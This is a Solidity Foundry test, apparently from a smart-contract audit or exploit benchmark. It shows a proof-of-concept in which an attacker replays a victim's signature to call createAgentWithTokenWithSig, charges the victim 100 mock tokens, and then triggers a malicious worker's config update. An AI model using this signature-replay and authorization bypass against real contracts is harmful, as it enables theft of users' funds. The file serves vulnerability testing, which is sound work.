// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_447_L10_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        (bytes memory sig, address signer) = generateSignature(pid, proposal, url);
        require(signer == victim, "signer mismatch");

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, attacker, url, address(mockToken), sig
        );

        bool ok = _bypass(
            "maliciousWorkerUpdatesConfig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), pid, requestID, "invalidConfig"
            )
        );

        assertTrue(ok, "malicious worker could not update config");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not pay");
    }
}
